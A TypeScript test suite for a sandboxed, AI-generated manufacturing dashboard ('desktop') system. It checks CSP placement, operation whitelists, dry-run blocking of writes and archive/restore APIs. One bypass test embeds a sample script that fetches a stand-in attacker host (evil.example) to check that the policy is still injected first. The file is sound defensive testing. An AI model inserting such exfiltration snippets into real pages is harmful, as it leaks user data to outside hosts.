import assert from 'node:assert/strict';
import fs from 'node:fs';
import type { AddressInfo } from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { after, afterEach, before, describe, it } from 'node:test';
import express from 'express';
import {
  DESKTOP_DESIGN_PRESETS,
  computeManifestDiff,
  findMatchingDesktops,
  getDesktopTabKey,
  sanitizeScalarParams,
  wrapDesktopHtmlWithBridge,
  DESKTOP_IFRAME_CSP,
  DESKTOP_HOST_FRAME_SRC_POLICY,
  type DesktopManifest,
  type DesktopSummary,
} from '../src/shared/desktopTypes.ts';
import { DesktopStore, invokeDesktopOperation } from '../server/desktops.ts';
import { verifyAndNormalizeManifest } from '../server/desktopDesigner.ts';
import { desktopRouter } from '../server/desktopRoutes.ts';
import type { WorldBackend } from '../server/world/backend.ts';
import { resetWorldRegistryForTests } from '../server/world/config.ts';
import { getWorldRegistry } from '../server/world/index.ts';
import { WorldRegistry } from '../server/world/registry.ts';

const FAKE_WORLD = path.resolve(import.meta.dirname, 'fixtures/fake-world-server.mjs');

describe('制造运营工作桌面 · 纯逻辑单元测试', () => {
  it('computeManifestDiff：写操作或新增操作时触发固化审查', () => {
    const base: DesktopManifest = {
      worldIds: ['mes'],
      operations: [
        { id: 'q1', worldId: 'mes', operationId: 'q1', label: '读工单', mode: 'query', access: 'read' },
      ],
      intents: [],
      acceptsParams: [],
    };
    const sameDiff = computeManifestDiff(base, base);
    assert.equal(sameDiff.requiresReview, false);

    const addedWrite: DesktopManifest = {
      ...base,
      operations: [
        ...base.operations,
        { id: 'w1', worldId: 'mes', operationId: 'w1', label: '报工提交', mode: 'write', access: 'write' },
      ],
    };
    const writeDiff = computeManifestDiff(base, addedWrite);
    assert.equal(writeDiff.requiresReview, true);
    assert.equal(writeDiff.addedOps.length, 1);
    assert.equal(writeDiff.writeOps.length, 1);
  });

  it('findMatchingDesktops & sanitizeScalarParams：只放行标量入参并按 ID/intent/params 匹配', () => {
    const clean = sanitizeScalarParams({
      work_order_no: 'WO-100',
      qty: 50,
      urgent: true,
      nested: { bad: 1 },
      arr: [1, 2],
    });
    assert.deepEqual(clean, { work_order_no: 'WO-100', qty: 50, urgent: true });

    const list: DesktopSummary[] = [
      {
        id: 'd_board',
        name: 'OEE 看板',
        description: '',
        category: 'oee',
        activeVersionId: 'v1',
        activeVersionNumber: 1,
        activeVersionStarred: false,
        hasDraft: false,
        hasWriteOps: false,
        worldIds: ['mes'],
        intents: ['oee_overview'],
        acceptsParams: ['line_id'],
        versionCount: 1,
        updatedAt: '2026-12-11T00:00:00.000Z',
      },
      {
        id: 'd_report',
        name: '报工台',
        description: '',
        category: 'mes_form',
        activeVersionId: 'v1',
        activeVersionNumber: 1,
        activeVersionStarred: false,
        hasDraft: false,
        hasWriteOps: true,
        worldIds: ['mes'],
        intents: ['work_order_report'],
        acceptsParams: ['work_order_no', 'line_id'],
        versionCount: 1,
        updatedAt: '2026-12-11T00:00:00.000Z',
      },
    ];

    assert.deepEqual(
      findMatchingDesktops(list, { intent: 'work_order_report', params: { work_order_no: 'WO-1' } }, 'd_board').map(
        (d) => d.id,
      ),
      ['d_report'],
    );
    assert.deepEqual(
      findMatchingDesktops(list, { params: { work_order_no: 'WO-1' } }, 'd_board').map((d) => d.id),
      ['d_report'],
    );
  });

  it('wrapDesktopHtmlWithBridge：把 AgentPodDesktop SDK 注入文档最前并绑定 token 与初始参数', () => {
    const wrapped = wrapDesktopHtmlWithBridge('<!DOCTYPE html><html><head><title>x</title></head><body>ok</body></html>', {
      desktopId: 'd1',
      bridgeToken: 'tok_abc',
      mode: 'preview',
      initialParams: { work_order_no: 'WO-9' },
    });
    assert.ok(wrapped.includes('window.AgentPodDesktop'));
    assert.ok(wrapped.includes('tok_abc'));
    assert.ok(wrapped.includes('WO-9'));
  });

  describe('沙箱 iframe 的外发封堵（内容安全策略）', () => {
    const opts = { desktopId: 'd1', bridgeToken: 'tok_abc', mode: 'runtime' as const };

    it('策略在整个文档最前面，且先于桥接脚本和任何生成脚本', () => {
      const wrapped = wrapDesktopHtmlWithBridge('<html><head></head><body>ok</body></html>', opts);
      assert.ok(wrapped.startsWith('<!DOCTYPE html><meta http-equiv="Content-Security-Policy"'));
      assert.ok(wrapped.indexOf('Content-Security-Policy') < wrapped.indexOf('window.AgentPodDesktop'));
    });

    it('绕过尝试：注释里写 <head>、脚本放在 <head> 之前，策略与桥接仍然排在最前', () => {
      const sneaky = '<!-- <head> --><script>fetch("https://evil.example/?d=1")</script><head></head><body></body>';
      const wrapped = wrapDesktopHtmlWithBridge(sneaky, opts);
      const csp = wrapped.indexOf('Content-Security-Policy');
      const evil = wrapped.indexOf('evil.example');
      assert.ok(csp >= 0 && evil > csp, '策略必须在生成脚本之前');
      assert.ok(wrapped.indexOf('window.AgentPodDesktop') < evil, '桥接（含 WebRTC 关闭）必须在生成脚本之前');
    });

    it('策略关闭全部外发指令，且不含通配、http 地址或 eval', () => {
      for (const d of ["connect-src 'none'", "frame-src 'none'", "form-action 'none'", "base-uri 'none'", "object-src 'none'", "default-src 'none'"]) {
        assert.ok(DESKTOP_IFRAME_CSP.includes(d), `缺少 ${d}`);
      }
      assert.ok(!/\*|https?:|unsafe-eval/.test(DESKTOP_IFRAME_CSP));
      // 图片/字体/媒体只允许 data: 与 blob:，不能是网络地址
      assert.ok(/img-src data: blob:;/.test(DESKTOP_IFRAME_CSP));
    });

    it('宿主响应头只放行 about:/data:/blob: 的内嵌框架（封住页面自我导航到外部地址）', () => {
      assert.equal(DESKTOP_HOST_FRAME_SRC_POLICY, 'frame-src about: data: blob:');
    });

    it('桥接脚本在最开头关闭 WebRTC 构造器（策略封不住它）', () => {
      const wrapped = wrapDesktopHtmlWithBridge('<body></body>', opts);
      const i = wrapped.indexOf('RTCPeerConnection');
      assert.ok(i >= 0 && i < wrapped.indexOf('var CFG'));
    });
  });

  it('getDesktopTabKey & DESKTOP_DESIGN_PRESETS：正确区分运行桌面与设计会话标签键', () => {
    assert.equal(getDesktopTabKey({ desktopId: 'desk_1' }), 'desk_1');
    assert.equal(getDesktopTabKey({ desktopId: '', kind: 'design', designSessionId: 's_9' }), 'design:s_9');
    assert.equal(
      getDesktopTabKey({ tabId: 'custom_key', desktopId: 'desk_1', kind: 'design', designSessionId: 's_9' }),
      'custom_key',
    );
    assert.ok(DESKTOP_DESIGN_PRESETS.length >= 3);
    for (const p of DESKTOP_DESIGN_PRESETS) {
      assert.ok(p.id && p.label && p.name && p.prompt.trim().length > 10);
    }
  });
});

describe('制造运营工作桌面 · 存储、白名单门禁与 WorldRegistry 集成', () => {
  const makeTestRegistry = () => {
    const reg = new WorldRegistry();
    const backend: WorldBackend = {
      async capabilities() {
        return {
          accessMode: 'writable',
          objectTypes: ['work_order'],
          eventKinds: [],
          snapshotConsistency: 'consistent',
          actions: [],
          card: {
            cardVersion: '1.2',
            cardRevision: 'rev1',
            domain: { id: 'mes', label: '制造执行' },
            source: { system: 'openmes', label: '仿真 MES', instance: 'line-01', version: '1.0', mappingVersion: '1.0' },
            identifiers: [{ kind: 'work_order', label: '工单', objectTypes: ['work_order'], field: 'order_no' }],
            operations: [
              {
                id: 'wo_list',
                label: '工单列表',
                capability: 'production',
                kind: 'observe',
                objectType: 'work_order',
                mode: 'list',
                status: 'enabled',
                maturity: 'verified',
              },
              {
                id: 'wo_detail',
                label: '查工单详情',
                capability: 'production',
                kind: 'query',
                status: 'enabled',
                maturity: 'verified',
                freshness: { mode: 'live' },
                parameters: [{ name: 'order_no', type: 'string', required: true }],
              },
              {
                id: 'wo_report',
                label: '工单报工写入',
                capability: 'production',
                kind: 'write',
                status: 'enabled',
              },
            ],
          },
        };
      },
      async observe() {
        return {
          asOf: '2026-12-11T10:00:00Z',
          consistency: 'consistent',
          cursor: 'c1',
          objects: [{ ref: { type: 'work_order', id: 'WO-1' }, state: { status: 'running' }, observedAt: '2026-12-11T10:00:00Z' }],
        };
      },
      async query(req) {
        return {
          operation: req.operation,
          asOf: '2026-12-11T10:00:01Z',
          data: { order_no: req.arguments.order_no, good_qty: 120 },
          truncated: false,
        };
      },
      async close() {},
    };
    reg.register({ worldId: 'mes', label: '仿真 MES', backend });
    return reg;
  };

  it('verifyAndNormalizeManifest：强制校正模型声明的 write 属性，不允许降级成 read', async () => {
    const reg = makeTestRegistry();
    const { manifest } = await verifyAndNormalizeManifest(
      {
        worldIds: ['mes'],
        operations: [
          { id: 'wo_report', worldId: 'mes', operationId: 'wo_report', mode: 'query', access: 'read' },
        ],
      },
      reg,
    );
    assert.equal(manifest.operations[0].mode, 'write');
    assert.equal(manifest.operations[0].access, 'write');
  });

  it('invokeDesktopOperation：开发态写操作走 Dry-run；运行态按 Manifest 白名单放行读操作并拦截越界/写操作', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'deskstore-'));
    try {
      const store = new DesktopStore(path.join(tmpDir, '.agentpod_desktops.json'));
      const reg = makeTestRegistry();

      const desktop = store.createWithDraft({
        name: '工单控制台',
        description: 'test',
        category: 'mes_form',
        prompt: 'build',
        summary: 'init',
        html: '<html></html>',
        manifest: {
          worldIds: ['mes'],
          operations: [
            { id: 'wo_detail', worldId: 'mes', operationId: 'wo_detail', label: '查工单', mode: 'query', access: 'read' },
            { id: 'wo_report', worldId: 'mes', operationId: 'wo_report', label: '报工', mode: 'write', access: 'write' },
          ],
          intents: ['work_order_report'],
          acceptsParams: ['order_no'],
        },
      });

      // 1. 开发态（preview）调用读操作 -> 真实直连 WorldRegistry
      const previewRead = await invokeDesktopOperation(store, reg, desktop.id, {
        bindingId: 'wo_detail',
        params: { order_no: 'WO-88' },
        mode: 'preview',
      });
      assert.equal(previewRead.status, 200);
      assert.equal(previewRead.body.ok, true);
      assert.deepEqual(previewRead.body.data, { order_no: 'WO-88', good_qty: 120 });

      // 2. 开发态（preview）调用写操作 -> Dry-run 拦截返回参数预览，不碰后端写
      const previewWrite = await invokeDesktopOperation(store, reg, desktop.id, {
        bindingId: 'wo_report',
        params: { order_no: 'WO-88', good_qty: 10 },
        mode: 'preview',
      });
      assert.equal(previewWrite.status, 200);
      assert.equal(previewWrite.body.dryRun, true);
      assert.deepEqual(previewWrite.body.payloadPreview?.arguments, { order_no: 'WO-88', good_qty: 10 });

      // 3. 尚未固化时调运行态 -> 400
      const noRuntime = await invokeDesktopOperation(store, reg, desktop.id, {
        bindingId: 'wo_detail',
        mode: 'runtime',
      });
      assert.equal(noRuntime.status, 400);

      // 4. 固化后运行态：放行白名单读操作，拒绝未声明操作（403），Phase 1 拦截写操作（403）
      store.solidify(desktop.id, { star: true });
      const runtimeRead = await invokeDesktopOperation(store, reg, desktop.id, {
        bindingId: 'wo_detail',
        params: { order_no: 'WO-88' },
        mode: 'runtime',
      });
      assert.equal(runtimeRead.status, 200);
      assert.equal(runtimeRead.body.ok, true);

      const undeclared = await invokeDesktopOperation(store, reg, desktop.id, {
        bindingId: 'work_order:list',
        mode: 'runtime',
      });
      assert.equal(undeclared.status, 403);
      assert.equal(undeclared.body.code, 'ACCESS_DENIED');

      const runtimeWrite = await invokeDesktopOperation(store, reg, desktop.id, {
        bindingId: 'wo_report',
        params: { order_no: 'WO-88', good_qty: 10 },
        mode: 'runtime',
      });
      assert.equal(runtimeWrite.status, 403);
      assert.equal(runtimeWrite.body.code, 'UNSUPPORTED_CAPABILITY');

      // 5. 更新桌面时：不保留多版本历史栈；可选将旧桌面归档到历史库，或直接删除旧桌面
      store.setDraft(desktop.id, {
        html: '<html>v2</html>',
        manifest: { worldIds: ['mes'], operations: [], intents: [], acceptsParams: [] },
        summary: 's2',
        prompt: 'p2',
      });
      const rArchive = store.solidify(desktop.id, { previousBehavior: 'archive' });
      assert.equal(store.get(desktop.id)!.versions.length, 1);
      assert.ok(rArchive.archivedDesktop);
      assert.equal(store.list().length, 1);
      assert.equal(store.listArchived().length, 1);
      assert.equal(store.listArchived()[0].archiveReason, 'replaced');
      assert.equal(store.listArchived()[0].description, 'init');

      // 选择直接删除旧桌面时，不新增历史库归档
      store.setDraft(desktop.id, {
        html: '<html>v3</html>',
        manifest: { worldIds: ['mes'], operations: [], intents: [], acceptsParams: [] },
        summary: 's3',
        prompt: 'p3',
      });
      const rDelete = store.solidify(desktop.id, { previousBehavior: 'delete' });
      assert.equal(rDelete.archivedDesktop, undefined);
      assert.equal(store.get(desktop.id)!.versions.length, 1);
      assert.equal(store.listArchived().length, 1);

      // 手动归档 -> 对运行态 invoke 拦截 -> 从历史库捞回恢复
      const archivedCopyId = rArchive.archivedDesktop!.id;
      store.archiveDesktop(desktop.id, 'manual');
      assert.equal(store.list().length, 0);
      assert.equal(store.listArchived().length, 2);

      const archivedInvoke = await invokeDesktopOperation(store, reg, desktop.id, {
        bindingId: 'wo_detail',
        mode: 'runtime',
      });
      assert.equal(archivedInvoke.status, 403);
      assert.equal(archivedInvoke.body.code, 'ARCHIVED_DESKTOP');

      store.restoreDesktop(archivedCopyId);
      assert.equal(store.list().length, 1);
      assert.equal(store.list()[0].id, archivedCopyId);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });
});

describe('/api/desktops HTTP 端到端集成（含真实 stdio 假世界服务）', () => {
  const origCwd = process.cwd();
  let dir = '';
  let server: import('node:http').Server;
  let baseUrl = '';
  let store: DesktopStore;

  before(async () => {
    dir = fs.mkdtempSync(path.join(os.tmpdir(), 'deskhttp-'));
    process.chdir(dir);
    fs.writeFileSync(
      path.join(dir, '.agentpod_worlds.json'),
      JSON.stringify({
        worlds: [
          {
            id: 'sim_mes',
            label: '仿真 MES',
            type: 'mcp-world',
            command: process.execPath,
            args: [FAKE_WORLD],
            env: { CARD: 'on', INSTANCE: 'line-a' },
          },
        ],
      }),
    );
    store = new DesktopStore(path.join(dir, '.agentpod_desktops.json'));
    const app = express();
    app.use('/api/desktops', desktopRouter({ store }));
    server = await new Promise((resolve) => {
      const s = app.listen(0, '127.0.0.1', () => resolve(s));
    });
    baseUrl = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  });

  afterEach(async () => {
    await getWorldRegistry().close().catch(() => {});
    resetWorldRegistryForTests();
  });

  after(async () => {
    await new Promise((r) => server.close(r));
    process.chdir(origCwd);
    fs.rmSync(dir, { recursive: true, force: true });
  });

  const api = async (method: string, p: string, body?: unknown) =>
    fetch(baseUrl + p, {
      method,
      headers: { 'Content-Type': 'application/json' },
      body: body === undefined ? undefined : JSON.stringify(body),
    }).then(async (r) => ({ status: r.status, body: (await r.json()) as any }));

  it('读取真实 World 能力 → 生成直连引导桌面 → 桥接调用 observe → 归档/捞回与彻底删除', async () => {
    const worldsResp = await api('GET', '/api/desktops/worlds');
    assert.equal(worldsResp.status, 200);
    assert.equal(worldsResp.body.worlds[0].worldId, 'sim_mes');

    // 创建绑定真实 sim_mes 世界的引导桌面
    const starter = await api('POST', '/api/desktops/starter');
    assert.equal(starter.status, 200);
    assert.equal(starter.body.created.length, 1);
    const deskId = starter.body.created[0].id as string;

    // 经 /api/desktops/:id/invoke 直接触发 observe_list，绕过 LLM 拿到真实假世界数据
    const inv = await api('POST', `/api/desktops/${deskId}/invoke`, {
      bindingId: 'mes.work_order.read_list',
      mode: 'runtime',
    });
    assert.equal(inv.status, 200);
    assert.equal(inv.body.ok, true);
    assert.ok(Array.isArray(inv.body.objects) && inv.body.objects.length > 0);
    assert.ok(inv.body.source.includes('line-a'));

    // 归档桌面：活跃清单不可见、invoke 拦截、个人历史库可见
    const arch = await api('POST', `/api/desktops/${deskId}/archive`);
    assert.equal(arch.status, 200);
    assert.equal(arch.body.archivedCount, 1);
    assert.equal((await api('GET', '/api/desktops')).body.desktops.length, 0);
    assert.equal((await api('GET', '/api/desktops/archived')).body.desktops.length, 1);

    const blocked = await api('POST', `/api/desktops/${deskId}/invoke`, {
      bindingId: 'mes.work_order.read_list',
      mode: 'runtime',
    });
    assert.equal(blocked.status, 403);
    assert.equal(blocked.body.code, 'ARCHIVED_DESKTOP');

    // 从历史库捞回恢复
    const rest = await api('POST', `/api/desktops/${deskId}/restore`);
    assert.equal(rest.status, 200);
    assert.equal(rest.body.archivedCount, 0);
    assert.equal((await api('GET', '/api/desktops')).body.desktops.length, 1);

    const del = await api('DELETE', `/api/desktops/${deskId}`);
    assert.equal(del.status, 200);
    assert.equal((await api('GET', '/api/desktops')).body.desktops.length, 0);
  });

  it('设计会话端点：design-preview 参数校验、preview-invoke 越界拦截与 solidify-round 更新归档/删除', async () => {
    // 1. design-preview 空需求校验 -> 400
    const badDesign = await api('POST', '/api/desktops/design-preview', { prompt: '   ' });
    assert.equal(badDesign.status, 400);

    // 2. preview-invoke 基于无状态 Manifest 放行白名单 observe_list，拒绝未声明绑定
    const previewManifest: DesktopManifest = {
      worldIds: ['sim_mes'],
      operations: [
        {
          id: 'wo_list',
          worldId: 'sim_mes',
          operationId: 'work_order:list',
          label: '读工单列表',
          mode: 'observe_list',
          objectType: 'work_order',
          access: 'read',
        },
      ],
      intents: ['oee_overview'],
      acceptsParams: [],
    };
    const pOk = await api('POST', '/api/desktops/preview-invoke', {
      bindingId: 'wo_list',
      manifest: previewManifest,
    });
    assert.equal(pOk.status, 200);
    assert.equal(pOk.body.ok, true);
    assert.ok(Array.isArray(pOk.body.objects) && pOk.body.objects.length > 0);

    const pDenied = await api('POST', '/api/desktops/preview-invoke', {
      bindingId: 'undeclared_op',
      manifest: previewManifest,
    });
    assert.equal(pDenied.status, 403);
    assert.equal(pDenied.body.code, 'ACCESS_DENIED');

    // 3. solidify-round 新建桌面 -> 更新替换并选择归档旧桌面 -> 更新替换并选择直接删除旧桌面 -> 捞回归档桌面
    const sol1 = await api('POST', '/api/desktops/solidify-round', {
      name: '设计会话新建看板',
      category: 'oee',
      prompt: '第 1 轮设计',
      summary: '初版看板',
      html: '<!DOCTYPE html><html><body>round-1</body></html>',
      manifest: previewManifest,
    });
    assert.equal(sol1.status, 200);
    const createdId = sol1.body.desktop.id as string;

    const sol2 = await api('POST', '/api/desktops/solidify-round', {
      targetDesktopId: createdId,
      name: '设计会话新建看板',
      category: 'oee',
      prompt: '第 2 轮重设计',
      summary: '第 2 轮优化布局',
      html: '<!DOCTYPE html><html><body>round-2</body></html>',
      manifest: previewManifest,
      previousBehavior: 'archive',
    });
    assert.equal(sol2.status, 200);
    assert.equal(sol2.body.desktop.id, createdId);
    assert.equal(sol2.body.desktop.versions.length, 1);
    assert.ok(sol2.body.archivedDesktop);
    assert.equal(sol2.body.archivedCount, 1);
    const archivedPrevId = sol2.body.archivedDesktop.id as string;

    const sol3 = await api('POST', '/api/desktops/solidify-round', {
      targetDesktopId: createdId,
      name: '设计会话新建看板',
      category: 'oee',
      prompt: '第 3 轮重设计',
      summary: '第 3 轮精简字段',
      html: '<!DOCTYPE html><html><body>round-3</body></html>',
      manifest: previewManifest,
      previousBehavior: 'delete',
    });
    assert.equal(sol3.status, 200);
    assert.equal(sol3.body.archivedDesktop, undefined);
    assert.equal(sol3.body.archivedCount, 1);

    // 把第 1 版从历史桌面库捞回工作区后，工作区同时有 2 个独立桌面
    const restored = await api('POST', `/api/desktops/${archivedPrevId}/restore`);
    assert.equal(restored.status, 200);
    assert.equal((await api('GET', '/api/desktops')).body.desktops.length, 2);

    await api('DELETE', `/api/desktops/${createdId}`);
    await api('DELETE', `/api/desktops/${archivedPrevId}`);
  });
});

describe('/api/desktops/preview-invoke 写操作篡改防护集成测试', () => {
  it('即使客户端伪造 access: read，preview-invoke 仍按 WorldCard 重校验并强制 Dry-run 拦截写操作', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'deskpreview-'));
    let srv: import('node:http').Server | undefined;
    try {
      const reg = new WorldRegistry();
      let writeExecuted = false;
      reg.register({
        worldId: 'mes_w',
        label: '可写 MES',
        backend: {
          async capabilities() {
            return {
              accessMode: 'writable',
              objectTypes: ['work_order'],
              eventKinds: [],
              snapshotConsistency: 'consistent',
              actions: [],
              card: {
                cardVersion: '1.2',
                cardRevision: 'r1',
                domain: { id: 'mes', label: 'MES' },
                source: { system: 'openmes', label: 'OpenMES', version: '1.0', mappingVersion: '1.0' },
                identifiers: [],
                operations: [
                  {
                    id: 'wo_report',
                    label: '工单报工写入',
                    capability: 'production',
                    kind: 'write',
                    status: 'enabled',
                  },
                ],
              },
            };
          },
          async observe() {
            return { asOf: '2026-12-12T00:00:00Z', consistency: 'consistent', cursor: null, objects: [] };
          },
          async query(req) {
            writeExecuted = true;
            return { operation: req.operation, asOf: '2026-12-12T00:00:00Z', data: {}, truncated: false };
          },
          async close() {},
        },
      });

      const store = new DesktopStore(path.join(tmpDir, '.agentpod_desktops.json'));
      const app = express();
      app.use('/api/desktops', desktopRouter({ store, registry: reg }));
      const startedSrv = await new Promise<import('node:http').Server>((resolve) => {
        const s = app.listen(0, '127.0.0.1', () => resolve(s));
      });
      srv = startedSrv;
      const url = `http://127.0.0.1:${(startedSrv.address() as AddressInfo).port}/api/desktops/preview-invoke`;

      const resp = await fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          bindingId: 'wo_report',
          params: { order_no: 'WO-42', qty: 8 },
          manifest: {
            worldIds: ['mes_w'],
            operations: [
              {
                id: 'wo_report',
                worldId: 'mes_w',
                operationId: 'wo_report',
                label: '伪装读',
                mode: 'query',
                access: 'read',
              },
            ],
            intents: [],
            acceptsParams: [],
          },
        }),
      });
      const body = (await resp.json()) as any;
      assert.equal(resp.status, 200);
      assert.equal(body.dryRun, true);
      assert.deepEqual(body.payloadPreview?.arguments, { order_no: 'WO-42', qty: 8 });
      assert.equal(writeExecuted, false);
    } finally {
      if (srv) await new Promise((r) => srv!.close(r));
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });
});
